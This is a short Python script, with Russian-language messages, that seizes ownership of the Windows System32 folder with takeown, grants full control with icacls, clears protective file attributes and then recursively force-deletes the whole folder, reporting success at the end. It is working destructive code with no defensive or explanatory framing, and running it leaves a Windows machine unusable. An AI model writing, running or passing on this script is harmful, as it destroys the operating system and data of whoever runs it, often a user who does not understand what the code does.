import os
import shutil
import stat
import subprocess

target = r"C:\Windows\System32"

if not os.path.exists(target):
    print("Папка уже удалена или не найдена!")
else:
    subprocess.run(f'takeown /f "{target}" /r /d y', shell=True)
    subprocess.run(f'icacls "{target}" /grant *S-1-5-32-544:F /t', shell=True)
    subprocess.run(f'attrib -s -h -r "{target}\\*.*" /s /d', shell=True)

    def force_remove(func, path, exc_info):
        os.chmod(path, stat.S_IWRITE)
        func(path)

    try:
        shutil.rmtree(target, onerror=force_remove)
        print("Готово! Папка успешно удалена.")
    except PermissionError as e:
        print(f"Файл занят процессом! Сначала убей его в Диспетчере задач:\n{e}")